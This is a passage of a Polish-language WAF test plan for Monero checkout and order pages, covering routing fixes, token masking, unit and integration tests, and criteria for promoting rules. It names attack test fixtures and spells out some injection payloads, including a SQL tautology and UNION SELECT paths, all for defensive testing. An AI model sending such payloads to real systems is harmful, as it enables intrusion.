Każdy jako payload w `body` (`csrf_token=[REDACTED]&address=<payload>`) na `/o/fixture-…/refund-address` **oraz**
w wariantach unikania: kodowanie URL, podwójne kodowanie, wielkość liter, białe znaki/`+`, encje HTML, fullwidth unicode.
Dziś zmierzone 0 dopasowań:

`xmr-body-address-sqli-tautology` (`4' OR '1'='1' --`), `xmr-body-address-sqli-union`,
`xmr-body-address-xss-script`, `xmr-body-address-javascript-uri`, `xmr-body-address-jndi`,
`xmr-body-address-cmd-cat`, `xmr-body-address-nullbyte`, `xmr-body-address-crlf`,
`xmr-body-address-overlong` (4001 znaków), `xmr-path-token-sqli` (`/o/x'%20UNION%20SELECT%201--`),
`xmr-path-checkout-sqli` (`/checkout/1%20UNION%20SELECT…`).

Szczególnie: reguła „kształt adresu” (np. pole `address` w body `refund-address` nie pasuje do
`^(monero:)?[45789][1-9A-HJ-NP-Za-km-z]{94}([1-9A-HJ-NP-Za-km-z]{11})?$` po trim) musi przejść **wszystkie**
przypadki z §5.1 (w tym CRLF, spacje, wklejone URI) — inaczej zablokuje kupującego przy zwrocie. Ponieważ
operator `regex` jest pomijany offline, taka reguła wymaga testu integracyjnego w OpenResty (§6.3), a nie tylko
`score-test`.

---

## 6. [PROPOZYCJA] Plan testów

### 6.1 Zmiany poza moimi plikami (do właścicieli; nie wykonane)

| Plik | Zmiana | Uzasadnienie |
|---|---|---|
| `waf/apps/apps.json`, `waf/apps/apps.example.json` | `hub.public_paths` += `"/checkout/"`, `"/o/"`; `hub.never_deceive` += `"/o/"`, `"/checkout/"` | F-1, F-5; §9 projektu mówi „ścieżki dodane do reguł WAF/proxy” — to jest to miejsce |
| `waf/lua/waf/event.lua` (`path_only`) | maskowanie `/o/<token>` z allow-listą sufiksów `/refund-address`, `/cancel` (jak `/d/`) | F-2 |
| `waf/conf/nginx.conf` (`map $uri $waf_log_path`) | druga linia dla `^/o/[^/]+` | F-2 |
| `waf/lua/waf/payload_cache.lua` | maskowanie `/o/<token>`; brak excerptu dla body `refund-address` (albo maskowanie wartości `address=`) | F-6, §14 projektu („nigdy adresy zwrotów”) |
| `ai-engineering/aie/common.py` (`SECRET_PATTERNS`) + `waf_cli.py` (`FIXTURE_LINK`) | wzorzec `/o/`, zwolnienie `/o/fixture-…` | F-2; spójność z walidatorem |
| `gunicorn.conf.py` (aplikacja) | maskowanie `/o/` w logu dostępu, jak `/d/` | [HIPOTEZA] — nie czytałem tego pliku w tym zadaniu, opis z komentarza `nginx.conf:42` |
| `waf/conf/public.conf` | rozstrzygnąć H-1: `proxy_hide_header Referrer-Policy` dla upstreamu albo brak `add_header` gdy upstream go ustawił | H-1 — dopiero po teście I-6 |

### 6.2 Testy jednostkowe Lua (`waf/tests/`, `aie test lua`, LuaJIT i Lua 5.1)

| Test (nazwa = chronione zachowanie) | Plik | Nie przejdzie bez |
|---|---|---|
| `T.shipped_registry_proxies_xmr_checkout_paths` — dla **prawdziwego** `apps/apps.json`: `/checkout/42`, `/o/<t>`, `/o/<t>/refund-address`, `/o/<t>/cancel` → `route == "proxy"` w monitor/deceive/challenge/enforce, `not_public == false` | nowy `test_registry_shipped.lua` (dziś żaden test nie ładuje `waf/apps/apps.json`; `test_fixtures.lua` używa `core.evaluate` bez routingu) | F-1 |
| `T.shipped_registry_never_deceives_order_pages` — `/o/<t>` z dopasowaniem *validated* w deceive → `honest429`, nigdy `decoy` | j.w. | F-5 |
| `T.shipped_registry_still_denies_admin_and_unknown` — `/admin`, `/api/v1`, `/o` (bez slasha), `/ox/…`, `/checkoutx` → deny | j.w. | regresja allow-listy (prefiks `"/o/"`, nie `"/o"`) |
| `T.event_path_masks_order_token` (+ warianty zakodowane `%2F`, `%6F`, podwójne, nieznany sufiks → `/o/[REDACTED]`) | `test_event.lua` | F-2 |
| `T.payload_excerpt_masks_order_token_and_refund_address` | `test_payload_cache.lua` | F-6 |
| `T.xmr_values_never_match_shipped_rules` — deterministyczny generator (stały LCG, bez `math.random` z zegarem) ≥ 10 000 wartości: 6 typów adresów (base58 blokowo, poprawne prefiksy/długości), tokeny 43 znaki base64url, 64 hex, URI `monero:` z 12 miejscami po przecinku, tokeny w kształcie Flask-WTF; każda w `body` i `args`; oczekiwane 0 dopasowań | nowy `test_xmr_values.lua` | F-3 jako stały strażnik dla nowych reguł z 05 |
| `T.benign_xmr_fixtures_hit_nothing` | już pokryte przez `test_fixtures.lua` po dodaniu §5.1 | — |

Kolejność TDD: najpierw testy F-1/F-2/F-5/F-6 (muszą być czerwone na dzisiejszym kodzie — pomiar §3 to potwierdza),
potem zmiany z §6.1.

### 6.3 Integracja przez bramkę (lokalnie, `infra/test/run.sh`, projekt `v2test`, nigdy produkcja)

Warunek: decyzja właściciela o uruchomieniu stosu testowego (tworzy kontenery/sieci `v2test`) i istniejąca trasa
`/checkout` + `/o/*` w aplikacji (faza 7) albo stub w `seed_hub.py`. Wymaga Dockera; tu **nie uruchomione**.

Zestaw żądań (stały, w repo, np. jako sekcja w `run.sh` obok kontroli 2.8), wysyłany przez `test-client`
(`probe.py http …`) z `CF-Connecting-IP` i nowym `CF-Ray` na każde żądanie:

| ID | Żądanie | monitor | enforce (po walidacji reguł z 05) | Sprawdzane poza statusem |
|---|---|---|---|---|
| I-1 | `GET /p/<slug>` → formularz z CSRF | 200 | 200 | — |
| I-2 | `POST /checkout/<id>` (CSRF z I-1, cookie sesji, `Origin`) | 303 → `/o/<t>` | 303 | `waf_event`: `action allow`, brak tokenu w `path` |
| I-3 | `GET /o/<t>` | 200, `Cache-Control: no-store` | 200 | jeden nagłówek `Referrer-Policy`, wartość efektywna |
| I-4 | `POST /o/<t>/refund-address` × 6 typów adresów + CRLF + spacje + wklejone URI | 200/303 (aplikacja decyduje o poprawności) | to samo — **żadnego 403/429 od WAF** | zdarzenia bez adresu i tokenu; `aie waf events` schema OK |
| I-5 | `POST /o/<t>/cancel` | 303 | 303 | j.w. |
| I-6 | I-4 wykonane z **prawdziwej przeglądarki** (Playwright, Chromium + Firefox) po załadowaniu I-3 | sukces CSRF/same-origin | sukces | H-1: jaki `Origin`/`Referer` dotarł do aplikacji; czy Flask-WTF przyjął żądanie |
| I-7 | 60× `GET /o/<t>` w 1 s z jednego IP | 200 (monitor) | od ~21. `429` z `Retry-After`, **nigdy 200 decoy** | `signals` zawiera `ratelimit` |
| I-8 | Ataki z §5.2 | 200 + `waf_event action log` | `challenge`/`block` zgodnie z tabelą §4 | `rules` w zdarzeniu = expect |
| I-9 | Ataki z §5.3 po dodaniu reguł 05 | 200 + event (experimental) | 200 dopóki experimental; 403 dopiero po walidacji | regex-reguły z 05 faktycznie działają w OpenResty (offline są `skipped`) |
| I-10 | Body > `limits.body_kb` (64 KB) na `/o/<t>/refund-address` | 413 albo zgodnie z adapterem (`status_reason=body_too_large`) | to samo | nie fail-open bez zdarzenia |
| I-11 | Po I-1…I-10: `grep` logów wszystkich kontenerów v2test i `waf.events` w bazie na wartości tokenów `/o/` i adresów | 0 trafień | 0 trafień | analog kontroli 2.8 (`run.sh:552-563`) |

Tryby: najpierw cały zestaw w `WAF_MODE=monitor`, potem `enforce` (i `deceive` dla I-7/I-8), zapis komend i wyników.

### 6.4 Regresja na każdej zmianie w `waf/`

`aie test lua` · `aie waf rules-validate waf/rules/core.json --fail-on medium` (bez **nowych** findingów;
istniejący WAF-1301 osobno) · `aie waf score-test` w monitor/challenge/enforce · `aie waf fp-report` ·
`aie waf fixtures validate --file waf/fixtures/benign.json` i `attacks.json` · `aie test evals`, gdy zmienia się `ai-engineering/`.

---

## 7. [PROPOZYCJA] Kryteria promocji nowych reguł XMR (experimental → validated)

Reguła z 05 dotycząca `/checkout` lub `/o/*` może przejść na `validated` dopiero, gdy **wszystkie** punkty są spełnione:

1. **F-1 i F-2 naprawione** (inaczej reguła na tych ścieżkach nie ma czego chronić, a jej zdarzenia wyciekają tokeny).
2. `aie waf rules-validate --fail-on medium`: zero findingów dla tej reguły.
3. Ataki: co najmniej jeden fixture na regułę **i** na każdy wariant unikania (URL, podwójne kodowanie, wielkość
   liter, białe znaki, encje, fullwidth; `body` **i** `args`, jeśli reguła deklaruje oba cele) z dokładnym `expect`;
   `aie waf score-test` zielony w monitor, challenge i enforce.
4. Benign: 0 dopasowań na `benign.json` (z §5.1) **i** 0 na deterministycznym zbiorze ≥ 10 000 wartości
   (`test_xmr_values.lua`) — `fp_rate = 0`.
5. Reguły `regex`: wynik z OpenResty (I-9), bo offline są `skipped`; reguła „kształt adresu” przepuszcza wszystkie
   6 typów adresów + CRLF + spacje + wklejone URI `monero:` (I-4).
6. Monitor na żywym ruchu (stagenet, za zgodą właściciela): co najmniej 7 dni **i** co najmniej 200 legalnych
   żądań `/o/*` (w tym ≥ 20 `refund-address`), 0 zdarzeń tej reguły na zamówieniach potwierdzonych jako legalne.
   `aie waf fp-report --samples <próbki właściciela> --allow-outside` (próbki poza repo; uwaga na ograniczenie
   wrappera `luajit` z §1 — próbki muszą być widoczne w kontenerze albo podane innym kanałem) → `fp_rate = 0`
   dla każdej reguły, która sama osiąga próg `block` (score ≥ 20).
7. Dopasowanie *validated* na `refund-address` nie zapisuje adresu ani tokenu w `payload_cache` (test z §6.2).
8. Ścieżki `/o/` w `never_deceive` (F-5): validated match → uczciwy 429/403, nigdy decoy 200 na stronie płatności.
9. `reviewed_by` ustawione (wymaga tego `test_fixtures.lua:25`), wpis w rejestrze zmian reguł, **zgoda właściciela**.
   Zmiana trybu aplikacji `hub` na `enforce` to osobna decyzja właściciela.

---

## 8. Reprodukcja pomiaru

Generator (Python stdlib, `random.Random(20261213)`):
- Adres: `bytes([net]) + 64 losowe bajty (+ 8 dla integrated) + 4 losowe bajty „checksum”`, kodowane base58 Monero
  blokami po 8 bajtów → 11 znaków (rozmiary dla ostatniego bloku `[0,2,3,5,6,7,9,10,11]`), alfabet
  `123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz`. Bajty sieci: mainnet 18/19/42
  (standard/integrated/subaddress → `4`/`4`/`8`), stagenet 24/25/36 (→ `5`/`5`/`7`). Asercja: pierwszy znak i długość 95/106.
- Token zamówienia: `base64url(32 bajty)` bez `=` (43 znaki, jak `secrets.token_urlsafe(32)`).
- CSRF (kształt Flask-WTF/itsdangerous): `b64url(json.dumps(<40 hex>)) + "." + b64url(4 B) + "." + b64url(20 B)`.
- tx hash: 32 losowe bajty hex; kwota: 12 miejsc po przecinku.
- Body: `application/x-www-form-urlencoded` (`quote_plus`), placeholder `[REDACTED]` niekodowany.

Silnik: `luajit $PWD/waf/tools/score.lua --rules $PWD/waf/rules/core.json --fixtures /dev/stdin --mode <m> < plik.json`.
Routing: skrypt Lua na stdin (`luajit - < harness.lua`) z `package.path = "<repo>/waf/lua/?.lua;"`,
`config.from_image` → `pipeline.compile` → `pipeline.decide` z atrapami `ngx.shared` jak w `waf/tests/test_pipeline.lua`,
`now = 1765584000`, `cf = {country = "PL"}`. Wariant what-if modyfikował tabelę rejestru **wyłącznie w pamięci**.
